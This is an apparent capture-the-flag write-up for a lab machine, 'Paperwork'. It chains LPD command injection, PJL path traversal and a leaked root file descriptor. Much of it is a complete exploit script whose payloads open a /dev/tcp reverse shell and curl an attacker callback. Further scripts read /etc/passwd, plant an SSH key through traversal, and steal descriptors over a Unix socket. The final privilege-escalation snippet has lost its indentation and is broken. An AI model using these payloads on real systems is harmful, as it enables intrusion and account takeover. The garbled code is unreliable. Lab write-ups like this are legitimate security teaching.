+++
title = "PaperWork"
tags = ["writeup"]
date = 2026-11-04
authors = ["Aniko"]
+++

# PAPERWORK Writeup

**Machine:** Paperwork  
**OS:** Linux  
**Difficulty:** Easy

## Summary

Paperwork is a *Linux* machine. It runs an intranet web page on **port 80** and a custom **Line Printer Daemon (LPD)** service on **port 1515**. The LPD service drops a user-controlled *job name* straight into a shell command, so we get ***command execution*** on the box as the `lp` user. From there, a loopback-only **PJL (Printer Job Language)** server has a ***path-traversal file read/write***; we use it to plant an *SSH key* and move across to `archivist`. Finally, a root daemon leaks a ***privileged file descriptor*** over a Unix socket, and that hands us ***root***.

## Table of Contents
- [Initial Foothold](#initial-foothold)
  - [Recon](#recon)
    - [Port Scan](#port-scan)
    - [Web Application](#web-application)
  - [Analysis](#analysis)
    - [Server Code Correction](#server-code-correction)
    - [Server Code Analysis](#server-code-analysis)
    - [Remediation](#remediation)
  - [Exploitation](#exploitation)
- [User privilage escalation](#user-privilage-escalation)
  - [Recon](#recon-1)
  - [Analysis](#analysis-1)
  - [Exploitation](#exploitation-1)
- [Privilege Escalation](#privilege-escalation)
  - [Recon](#recon-2)
  - [Analysis](#analysis-2)
  - [Exploitation](#exploitation-2)
- [Conclusion](#conclusion)

## Initial Foothold

### Recon

#### Port Scan

We start with an **Nmap** scan. `-sC` runs the *default scripts*, `-sV` detects *service versions*, and `-O` tries to guess the *OS*.

```sh
$ cat scan.txt
# Nmap 7.92 scan initiated Sun Nov  1 21:33:17 2026 as: nmap -sC -sV -O -oN scan.txt 10.129.191.193
Nmap scan report for paperwork.htb (10.129.191.193)
Host is up (0.048s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Ubuntu 5ubuntu5.4 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.0 (Ubuntu)
|_http-title: Intranet | Document Archiving Service
|_http-server-header: nginx/1.28.0 (Ubuntu)
1515/tcp open  ifor-protocol?
| fingerprint-strings:
|   TerminalServer, TerminalServerCookie:
|_    Archive_Printer is ready and printing.
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.92%E=4%D=11/1%OT=22%CT=1%CU=36043%PV=Y%DS=2%DC=I%G=Y%TM=6AE7A22
OS:2%P=x86_64-redhat-linux-gnu)SEQ(SP=FE%GCD=1%ISR=103%TI=Z%CI=Z%II=I%TS=A)
OS:SEQ(SP=FE%GCD=1%ISR=103%TI=Z%CI=Z%TS=A)OPS(O1=M552ST11NW9%O2=M552ST11NW9
OS:%O3=M552NNT11NW9%O4=M552ST11NW9%O5=M552ST11NW9%O6=M552ST11)WIN(W1=FE88%W
OS:2=FE88%W3=FE88%W4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M552NN
OS:SNW9%CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y
OS:%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR
OS:%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=N)U1(R=Y%DF
OS:=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40
OS:%CD=S)

Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Nov  1 21:33:38 2026 -- 1 IP address (1 host up) scanned in 21.02 seconds
```

The host runs a *web server* on **port 80** and an *unknown service* on **port 1515**. Nmap can't name the service on 1515, but its banner says *"Archive_Printer is ready and printing."* The default **LPD** port from RFC 1179 is **515**, so port **1515** is most likely a ***custom LPD implementation***. We look at it closely later.

Before we browse the site, we add the hostname to our `/etc/hosts` file:

```sh
$ echo "10.129.191.193 paperwork.htb" | sudo tee -a /etc/hosts
```

#### Web Application

![Paperwork intranet homepage](/images/PaperWorkWP.png)

The web app shows a *System Configuration* panel: the protocol, the **target queue**, and the internal processor. The target queue is set to `archive_intake` — ***keep this in mind, it matters later***.

The internal processor ships as a *zip archive* we can download:

```sh
$ wget http://paperwork.htb/download/archive
$ unzip paperwork-archive-v1.02.zip
Archive:  paperwork-archive-v1.02.zip
  inflating: server.py
```

### Analysis

#### Server Code Correction

The archive holds a single file, `server.py`. Running it locally fails right away with an ***indentation error***:

```sh
$ python server.py
  File "server.py", line 47
    parts = chunk[1:].decode(errors='ignore').split()
IndentationError: unexpected indent
```

The error sits in the `handle_print_job` function. Lines **47 to 71** are indented *one tab too far*, so we pull one tab off each line. Here is the fixed function:

```python
    def handle_print_job(self, data):
        queue = data[1:].decode().strip()

        if queue not in VALID_QUEUE:
            print(f"{self.id} Rejected: Invalid queue '{queue}'")
            self.sock.send(b'\x01')
            return
        print(f"{self.id} Accepted job for queue: {queue}")
        while True:
            chunk = self.sock.recv(1024)
            if not chunk: break

            subcommand = chunk[0]
            self.sock.send(b'\x00')
            parts = chunk[1:].decode(errors='ignore').split()
            if not parts: continue

            size = int(parts[0])
            content = b""
            while len(content) < size:
                content += self.sock.recv(size - len(content) + 1)

            decoded_content = content.decode(errors='ignore')

            job_name = "Unknown"
            for line in decoded_content.split('\n'):
                line = line.strip()
                if line.startswith('J'):
                    job_name = line[1:]
                    break

            print(f"{self.id} Executing archive for: {job_name}")
            subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)

            self.sock.send(b'\x00')
            self.sock.send(b'\x00')
            while self.sock.recv(4096):
                pass
            break
```

Running it again throws a new error: the `os` module is used on *line 6* but ***never imported***:

```sh
$ python server.py
Traceback (most recent call last):
  File "server.py", line 6, in <module>
    VALID_QUEUE = os.environ.get("LPD_QUEUE")
                  ^^
NameError: name 'os' is not defined. Did you forget to import 'os'?
```

We add the missing import at the top:

```python
import socket
import threading
import subprocess
import os
```

Now the server starts:

```sh
$ python server.py
[*] LPD Server listening on 1515
```

With the server running, we can read the code properly.

#### Server Code Analysis

The app is a [*Line Printer Daemon*](https://www.rfc-editor.org/info/rfc1179) listening on **port 1515**. It roughly follows **RFC 1179**, but several parts *don't match the protocol*, so it can't handle a normal print job without a ***custom client***.

On line 6, the server reads the queue name from an *environment variable*:

```python
VALID_QUEUE = os.environ.get("LPD_QUEUE")
```

The web *System Configuration* page sets the target queue to `archive_intake`, so we can assume `LPD_QUEUE=archive_intake` on the server.

The queue check has a weakness of its own. `VALID_QUEUE` is a *string*, so `queue not in VALID_QUEUE` is a ***substring match, not an exact match***. Any piece of `archive_intake` (like `archive` or `intake`) is accepted. And if `LPD_QUEUE` is unset, `VALID_QUEUE` is `None` and the `in` check blows up with a `TypeError`.

The real problem is an ***OS command injection*** in `handle_print_job`. The server takes the *job name* from the control file (the line starting with `J`) and drops it ***straight into a shell command***:

```python
job_name = line[1:]
...
subprocess.Popen(f"echo 'Archive: {job_name}' >> /tmp/archive.log", shell=True)
```

The job name is wrapped in *single quotes* and run with `shell=True`. The input is ***never sanitized***, so we can close the quote, add our own command, and comment out the rest. If the job name is:

```
'; id ; #
```

the shell receives this command:

```sh
echo 'Archive: '; id ; #' >> /tmp/archive.log
```

The first `'` *closes the string*, `;` *starts a new command*, `id` ***runs***, and `#` comments out the rest, so the trailing `' >> /tmp/archive.log` is ignored.

#### Remediation

The fix is to ***avoid the shell completely***. Use an argument list with `shell=False`, and write the log line with plain Python file I/O:

```python
with open("/tmp/archive.log", "a") as log:
    log.write(f"Archive: {job_name}\n")
```

If you really need a shell command, pass the arguments as a *list* and ***never use*** `shell=True`. The queue check should also be an *exact match* (`if queue != VALID_QUEUE:`), and the job name should be checked against a ***strict pattern*** before use.

### Exploitation

The exploit sends a job using the *same protocol flow* the server expects:

1. Send command `02` with the queue name — this *starts a job*.
2. Send sub-command `02` with the *control file* size and name.
3. Send the control file. One line is the `J` line — ***our injection***.
4. Send a *zero byte* to end the control file.

The exploit uses a *delay ladder* between packets. On some runs the kernel *merges* the queue packet and the sub-command packet, and the server rejects the job. That rejection happens ***before*** `subprocess.Popen` is ever called, so a retry ***never fires the payload twice***.

The script has four payload modes:

- `shell` — opens a ***reverse shell*** over `/dev/tcp`.
- `verify` — sends an *HTTP request* back to us to confirm execution.
- `file` — writes `id` output to `/tmp/pwned`.
- `sleep` — delays **8 seconds** to confirm a *blind* injection.

Before running the exploit, we start a *listener*. The `--lhost` value must be our ***VPN (tun0) address***, not `127.0.0.1`:

```sh
$ nc -lvnp 4444
```

Then we run the exploit in a second terminal:

```sh
$ python3 archive_ghost.py 10.129.191.193 -m shell --lhost <tun0_ip> --lport 4444
```

Full exploit script:

```python
#!/usr/bin/env python3
"""
LPD Archive RCE — "ARCHIVE_GHOST" (RFC 1179 edition)
====================================================
Exploits a command injection in the LPD print-job handler
(archive_intake queue) to achieve remote code execution.

Protocol: RFC 1179 — Line Printer Daemon Protocol
          https://www.rfc-editor.org/rfc/rfc1179

Style: NSA/TAO clinical terminal aesthetic.
Color: stone-color (pip install stone-color)
"""

import argparse
import logging
import random
import socket
import sys
import time
from pathlib import Path

from stone_color.messages import printf

# ----------------------------------------------------------------------
# RFC 1179 constants
# ----------------------------------------------------------------------
DEFAULT_QUEUE = "archive_intake"
DEFAULT_PORT  = 1515          # RFC says 515; HTB target uses 1515
MAX_RETRIES   = 10
ACK_ACCEPT    = b"\x00"       # positive acknowledgement (RFC 1179 §3.1)
ACK_REJECT    = b"\x01"       # negative acknowledgement (any non-zero)

# Daemon command codes (RFC 1179 §5)
CMD_RECEIVE_JOB    = 2        # 02 – Receive a printer job
# Sub-command codes (RFC 1179 §6)
SUBCMD_ABORT       = 1        # 01 – Abort job
SUBCMD_CONTROL     = 2        # 02 – Receive control file
SUBCMD_DATA        = 3        # 03 – Receive data file

# Inter-packet delay ladder: 50 ms is enough on loopback,
# but we back off if the kernel coalesces the queue packet
# with the sub-command packet.
DELAY_LADDER_MS = [50, 100, 200, 300, 500, 750, 1000]

# ----------------------------------------------------------------------
# Logging
# ----------------------------------------------------------------------
LOG = logging.getLogger("archive_ghost")
LOG.setLevel(logging.DEBUG)

_file_handler = logging.FileHandler("archive_ghost.log")
_file_handler.setFormatter(
    logging.Formatter("%(asctime)s | %(levelname)-8s | %(message)s")
)
LOG.addHandler(_file_handler)

# ----------------------------------------------------------------------
# UI helpers
# ----------------------------------------------------------------------
C_BANNER = "{#4ec9b0}"
C_INFO   = "{#569cd6}"
C_OK     = "{#6a9955}"
C_WARN   = "{#dcdcaa}"
C_ERR    = "{#f44747}"
C_DIM    = "{#808080}"
C_RESET  = "{#reset}"

BANNER = r"""
,----,------------------------------,------.
| ## |                              |    - |
| ## |                              |    - |
|    |------------------------------|    - |
|    ||............................||      |
|    ||,-                        -.||      |
|    ||___                      ___||    ##|
|    ||---`--------------------'---||      |
`--mb'|_|______________________==__|`------'
"""


def banner():
    printf(BANNER, color=True)
    printf(
        f"{C_DIM}  queue: archive_intake  |  injection: shell=True  |  "
        f"mode: blind RCE  |  proto: RFC 1179{C_RESET}\n"
    )


def info(msg):
    printf(f"{C_INFO}[*]{C_RESET} {msg}")


def ok(msg):
    printf(f"{C_OK}[+]{C_RESET} {msg}")


def warn(msg):
    printf(f"{C_WARN}[!]{C_RESET} {msg}")


def err(msg):
    printf(f"{C_ERR}[-]{C_RESET} {msg}")


# ----------------------------------------------------------------------
# Payload construction
# ----------------------------------------------------------------------
def build_payload(mode: str, lhost: str, lport: int) -> str:
    """
    Return the *injection string* that will be placed after the 'J'
    in the control file.  The control file builder adds the 'J' prefix.
    """
    if mode == "shell":
        # /bin/sh (dash) lacks /dev/tcp — invoke bash explicitly.
        cmd = f"/bin/bash -c '/bin/bash -i >& /dev/tcp/{lhost}/{lport} 0>&1'"
    elif mode == "verify":
        cmd = f"curl -s http://{lhost}:{lport}/pwned"
    elif mode == "file":
        cmd = "id > /tmp/pwned"
    elif mode == "sleep":
        cmd = "sleep 8"
    else:
        raise ValueError(f"unknown mode: {mode}")

    # Break out of the single-quoted string in the vulnerable
    # echo 'Archive: {job_name}' >> /tmp/archive.log
    return f"'; {cmd} ; #"


# ----------------------------------------------------------------------
# RFC 1179 control-file builder
# ----------------------------------------------------------------------
def build_control_file(injection: str, hostname: str) -> bytes:
    """
    Build a minimal, RFC 1179 §7-compliant control file.

    Required lines:
      H<host>   – responsible host   (§7.2)
      P<user>   – responsible user   (§7.8)
    The injection goes into the optional J line (§7.4):
      J'; <cmd> ; #
    """
    # RFC 1179 §7: no leading whitespace after the command character.
    # We do not need a data-file ('f', 'l', 'p', etc.) because the
    # vulnerability is triggered when the daemon parses the J line.
    return (
        f"H{hostname}\n"
        f"Poperator\n"
        f"J{injection}\n"
    ).encode()


# ----------------------------------------------------------------------
# RFC 1179 exploit primitive
# ----------------------------------------------------------------------
def deliver(
    host: str,
    port: int,
    queue: str,
    injection: str,
    inter_packet_delay: float,
    timeout: float = 5.0,
) -> str:
    """
    Send an RFC 1179 print job.

    Returns one of:
      "ok"        – queue accepted, control file parsed, J line executed
      "coalesced" – queue packet merged with sub-command; no execution
      "error"     – unexpected ack or I/O failure
    """
    # --- Build a compliant control file --------------------------------
    job_number = f"{random.randint(0, 999):03d}"
    hostname   = socket.gethostname()
    control_name = f"cfA{job_number}{hostname}"          # §6.2
    control_body = build_control_file(injection, hostname)
    control_size = len(control_body)

    LOG.debug("Control file name: %s", control_name)
    LOG.debug("Control file body:\n%s", control_body.decode(errors="replace"))

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)

    try:
        s.connect((host, port))
        info(f"TCP connection established to {host}:{port}")

        # --- Step 1: command 02 – Receive a printer job ---------------
        # RFC 1179 §5.2: [02] [Queue] [LF]
        s.sendall(bytes([CMD_RECEIVE_JOB]) + queue.encode() + b"\n")

        # RFC 1179 says the client MUST read an ack here, but the
        # target daemon never sends one.  Reading would block forever,
        # so we skip it and use the sub-command ack as our sync point.
        # -----------------------------------------------------------------
        if inter_packet_delay > 0:
            time.sleep(inter_packet_delay)

        # --- Step 2: sub-command 02 – Receive control file ------------
        # RFC 1179 §6.2: [02] [Count] SP [Name] LF
        subcmd = (
            bytes([SUBCMD_CONTROL])
            + f"{control_size} {control_name}\n".encode()
        )
        s.sendall(subcmd)

        ack1 = s.recv(1)

        if ack1 == ACK_REJECT:
            warn(
                f"queue rejected (inter-packet {inter_packet_delay*1000:.0f}ms "
                f"too short — packets coalesced)"
            )
            LOG.warning(
                "ACK_REJECT from %s:%s (delay=%.0fms)",
                host, port, inter_packet_delay * 1000,
            )
            return "coalesced"

        if ack1 != ACK_ACCEPT:
            err(f"unexpected sub-command ack: {ack1!r}")
            LOG.error("Unexpected ACK %r", ack1)
            return "error"

        info("queue accepted — control-file sub-command acknowledged")

        # --- Step 3: send the control-file body -----------------------
        s.sendall(control_body)

        # --- Step 4: RFC 1179 §6.2 zero-octet terminator ---------------
        s.sendall(b"\x00")

        # The target daemon replies with two NUL bytes after parsing
        # the control file.  We read them as an execution ack.
        try:
            s.recv(2)
        except socket.timeout:
            pass

        LOG.info("Injection delivered via control file J line: %s", injection)
        return "ok"

    except socket.timeout:
        err("socket timeout during handshake")
        LOG.error("Timeout connecting to %s:%s", host, port)
        return "error"
    except ConnectionRefusedError:
        err(f"connection refused by {host}:{port}")
        LOG.error("Connection refused")
        return "error"
    finally:
        s.close()


def exploit(
    host: str,
    port: int,
    queue: str,
    injection: str,
    ladder_ms: list[int] | None = None,
) -> bool:
    """
    Retry loop with an escalating inter-packet delay.

    ACK_REJECT is a clean signal: the server rejected the job *before*
    calling subprocess.Popen, so retrying cannot double-fire the payload.
    """
    ladder = ladder_ms or DELAY_LADDER_MS

    for attempt, delay_ms in enumerate(ladder, 1):
        delay = delay_ms / 1000.0
        printf(
            f"{C_DIM}  └─ attempt {attempt:02d}/{len(ladder)} "
            f"(inter-packet={delay_ms:>4d}ms){C_RESET}"
        )

        result = deliver(host, port, queue, injection, inter_packet_delay=delay)

        if result == "ok":
            return True

        if result == "coalesced" and attempt < len(ladder):
            warn("retrying with longer inter-packet delay (no execution occurred)")

    err(f"payload delivery failed after {len(ladder)} attempts")
    return False


# ----------------------------------------------------------------------
# CLI
# ----------------------------------------------------------------------
def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="archive_ghost",
        description="LPD archive_intake command-injection exploit (RFC 1179)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
payload modes:
  shell    reverse shell via /dev/tcp (requires bash on target)
  verify   HTTP callback to confirm RCE (start a listener)
  file     write `id` output to /tmp/pwned
  sleep    blind timing test (8s delay)

RFC 1179 notes:
  • Command 02 carries a mandatory LF after the queue name (§5.2).
  • The control file is sent with sub-command 02, not an ad-hoc 0x00.
  • A zero octet terminates the control file (§6.2).
  • The target daemon does not acknowledge the queue name, so the
    sub-command ack is used as the synchronisation primitive.
""",
    )
    p.add_argument("target", help="target IP or hostname")
    p.add_argument(
        "-p", "--port", type=int, default=DEFAULT_PORT,
        help=f"LPD port (default: {DEFAULT_PORT})",
    )
    p.add_argument(
        "-q", "--queue", default=DEFAULT_QUEUE,
        help=f"queue name (default: {DEFAULT_QUEUE})",
    )
    p.add_argument(
        "-m", "--mode",
        choices=("shell", "verify", "file", "sleep"),
        default="verify",
        help="payload mode (default: verify)",
    )
    p.add_argument(
        "--lhost", default="127.0.0.1",
        help="callback / reverse-shell host",
    )
    p.add_argument(
        "--lport", type=int, default=4444,
        help="callback / reverse-shell port",
    )
    p.add_argument(
        "--delay", type=int, default=None, metavar="MS",
        help="fixed inter-packet delay in ms (overrides the ladder)",
    )
    p.add_argument(
        "--no-banner", action="store_true",
        help="suppress the ASCII banner",
    )
    p.add_argument(
        "--debug", action="store_true",
        help="enable verbose debug logging to stderr",
    )
    return p.parse_args()


# ----------------------------------------------------------------------
# Main
# ----------------------------------------------------------------------
def main() -> int:
    args = parse_args()

    if args.debug:
        LOG.setLevel(logging.DEBUG)
        sh = logging.StreamHandler(sys.stderr)
        sh.setFormatter(logging.Formatter("[%(levelname)s] %(message)s"))
        LOG.addHandler(sh)

    if not args.no_banner:
        banner()

    # Summary block
    info(f"target      : {args.target}:{args.port}")
    info(f"queue       : {args.queue}")
    info(f"payload     : {args.mode}")
    info(f"protocol    : RFC 1179 (LPD)")
    if args.mode in ("shell", "verify"):
        info(f"callback    : {args.lhost}:{args.lport}")
    printf("")

    # Build injection string
    injection = build_payload(args.mode, args.lhost, args.lport)
    LOG.debug("Raw injection string: %s", injection)

    # Fire
    ladder = [args.delay] if args.delay is not None else DELAY_LADDER_MS
    if exploit(args.target, args.port, args.queue, injection, ladder_ms=ladder):
        ok("payload executed — target compromised")
        if args.mode == "shell":
            ok(f"check your listener: nc -lvnp {args.lport}")
        elif args.mode == "verify":
            ok(f"check your web server for a hit from {args.target}")
        elif args.mode == "file":
            ok("verify with: cat /tmp/pwned (post-access)")
        elif args.mode == "sleep":
            ok("if the request took ~8s, injection is confirmed")
        printf("")
        printf(f"{C_DIM}  log: {Path('archive_ghost.log').resolve()}{C_RESET}")
        return 0

    err("operation failed — target may be patched or unreachable")
    return 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        printf(f"\n{C_WARN}[!]{C_RESET} interrupted by operator\n")
        sys.exit(130)
```

## User privilage escalation

The foothold shell runs as `lp` (*uid 7*), a **low-privilege service account**. The *user flag* lives in `archivist`'s home directory, so we need to ***pivot to that account***.

### Recon

From the foothold shell, we list the services listening *locally*:

```sh
lp@paperwork:/$ ss -tlnp
State   Recv-Q  Send-Q   Local Address:Port   Peer Address:Port
LISTEN  0       5        127.0.0.1:9100       0.0.0.0:*
...
```

A service is bound to `127.0.0.1:9100`, the standard *raw-printing / JetDirect* port. It listens on ***loopback only***, so the external Nmap scan never saw it — but ***we can reach it now*** that we have a shell on the box.

We look for what runs it:

```sh
lp@paperwork:/$ find / -iname "*jetdirect*" 2>/dev/null
/etc/systemd/system/jetdirect.service
/home/archivist/printer/jetdirect.py
```

The systemd unit shows the service runs as ***`archivist`***, with its working directory and a log file under `/home/archivist/printer/`:

```ini
[Service]
User=archivist
WorkingDirectory=/home/archivist/printer/
ExecStart=/usr/bin/python3 jetdirect.py 9100 /home/archivist/printer/ /home/archivist/printer/logs/commands.log
```

The script is a ***PJL (Printer Job Language)*** server. PJL has a *file-system command set* (`FSQUERY`, `FSUPLOAD`, `FSDOWNLOAD`, ...) that real printers use to expose their internal storage. Here, those commands are mapped onto the ***real filesystem***, rooted at the `archivist`-owned directory `/home/archivist/printer/`.

### Analysis

PJL names files with a *volume prefix* (`0:`) and *backslash separators*, e.g. `0:\logs\commands.log`. The server turns a PJL path into a real path in `Filesystem._translate()`:

```python
def _translate(self, name):
    clean = name.split(":", 1)[-1]     # drop the "0:" volume prefix
    clean = clean.replace("\\", "/")   # PJL backslashes -> POSIX slashes
    return os.path.normpath(os.path.join(self.root, clean))
```

The flaw: ***nothing checks that the result is still under*** `self.root`. `os.path.normpath` collapses `..` segments *after* the join, so a name full of `..` walks ***straight out of the printer root***:

```
0:\..\..\..\..\etc\passwd
    -> os.path.join("/home/archivist/printer/", "../../../../etc/passwd")
    -> normpath(...) -> /etc/passwd
```

Both `FSUPLOAD` (device → host, i.e. ***read***) and `FSDOWNLOAD` (host → device, i.e. ***write***) go through `_translate()`, so the traversal gives us ***arbitrary-file read and write*** as `archivist`.

The fix is to *resolve* the final path and ***reject anything outside the root*** before touching it — e.g. `os.path.realpath()` plus a check that the result starts with the (also resolved) root directory.

### Exploitation

PJL messages are framed by the *Universal Exit Language (UEL)* escape sequence `\x1b%-12345X`, so we drive the raw socket from a short Python script.

First we confirm the ***read*** primitive by pulling `/etc/passwd` through the traversal:

```python
#!/usr/bin/env python3
import socket

UEL = b"\x1b%-12345X"
target = ("127.0.0.1", 9100)

job = (
    UEL + b"@PJL FSUPLOAD FORMAT:BINARY "
    b'NAME="0:\\..\\..\\..\\..\\etc\\passwd" OFFSET=0 SIZE=2000\r\n'
    + UEL
)

s = socket.socket()
s.connect(target)
s.sendall(job)
print(s.recv(4096).decode(errors="ignore"))
s.close()
```

The server returns `/etc/passwd`, which ***confirms the traversal***.

Now we turn the ***write*** primitive into a real shell. We drop our *SSH public key* into `archivist`'s `authorized_keys`. From the root `/home/archivist/printer/`, the name `0:\..\..\..\home\archivist\.ssh\authorized_keys` resolves to `/home/archivist/.ssh/authorized_keys`:

```python
#!/usr/bin/env python3
import socket

UEL = b"\x1b%-12345X"
target = ("127.0.0.1", 9100)

pubkey = open("/home/kali/.ssh/id_ed25519.pub", "rb").read()

job = (
    UEL + b"@PJL FSDOWNLOAD FORMAT:BINARY "
    + b"SIZE=%d " % len(pubkey)
    + b'NAME="0:\\..\\..\\..\\home\\archivist\\.ssh\\authorized_keys"\r\n'
    + pubkey
    + UEL
)

s = socket.socket()
s.connect(target)
s.sendall(job)
s.close()
```

The `FSDOWNLOAD` body is the *key bytes*, and `SIZE` must be their ***exact length***. (If `~/.ssh` doesn't exist yet, create it first with the same write primitive, or append to a file that already exists in the home directory.)

With the key in place, we log in over **SSH** and grab the *user flag*:

```sh
$ ssh -i ~/.ssh/id_ed25519 archivist@paperwork.htb
archivist@paperwork:~$ cat user.txt
```

We now have a ***stable shell as `archivist`*** — exactly the account the next stage needs.

## Privilege Escalation

### Recon

A daemon running as ***root*** listens on a *Unix socket*:
```sh
ls -la /run/paperwork/mgmt.sock
# srw-rw---- 1 root archivist 0 ... /run/paperwork/mgmt.sock
```

It's owned `root:archivist`, so it's ***reachable now that we're `archivist`***. The interesting file `/etc/paperwork/admin_pins.conf` is `-rw-------` (***root-only***), so we can't read it directly. But the daemon ***opens it at startup and keeps that file descriptor alive***.

### Analysis

The daemon watches `/home/archivist/printer/logs/commands.log` (***writable by `archivist`***) for the strings `FSQUERY`, `FSUPLOAD`, or `FSDOWNLOAD`.

When a client connects to `mgmt.sock` *after* one of those strings shows up in the log, the daemon hands the client **two** file descriptors — its own log fd *and* the ***root-owned `admin_pins.conf` fd*** — over `SCM_RIGHTS` ancillary data. `SCM_RIGHTS` is a *legitimate* Unix way to pass open file descriptors between processes; here it's fired by a ***weak log check instead of any real authentication***.


### Exploitation

```sh
# Satisfy the trigger condition
echo "FSUPLOAD" >> /home/archivist/printer/logs/commands.log
```

```python
import socket, array, os

s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/run/paperwork/mgmt.sock")
s.send(b"\n")

fds = array.array("i")
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_SPACE(2 * fds.itemsize))

for level, type_, data in ancdata:

if level == socket.SOL_SOCKET and type_ == socket.SCM_RIGHTS:

fds.frombytes(data[: len(data) - (len(data) % fds.itemsize)])

for fd in fds:
print(os.pread(fd, 4096, 0).decode(errors='ignore'))
```

`os.pread()` on the *leaked fd* reads the file content ***straight through the kernel's open file description***, skipping on-disk permissions entirely. Permission checks happen at `open()` time, ***not at `read()` time***, and the daemon already opened the fd as **root**.

> **Note; on the use of AI**
>
> Parts of this writeup were put together with the help of an *AI assistant*. To be fair, here is ***what the AI did and what it did not do***.
>
> **The AI helped with:**
> - *Turning my raw notes into clean English* and fixing grammar.
> - *Shaping the structure* — splitting each stage into **Recon → Analysis → Exploitation**.
> - *Explaining the "why"* behind each bug, e.g. why `os.path.normpath` lets `..` escape the printer root.
>
> **Stayed fully human:**
> - All the ***real work on the box*** — scanning, reading the source, finding the bugs — was mine.
> - Every ***command, flag, and payload was run and verified by hand***. The AI had ***no access*** to the machine.
> - The ***final call*** on whether a step is correct is mine.
>
> So treat the AI as an *editor and explainer*, not the hacker. If something here is wrong, ***that's on me, not the model***.
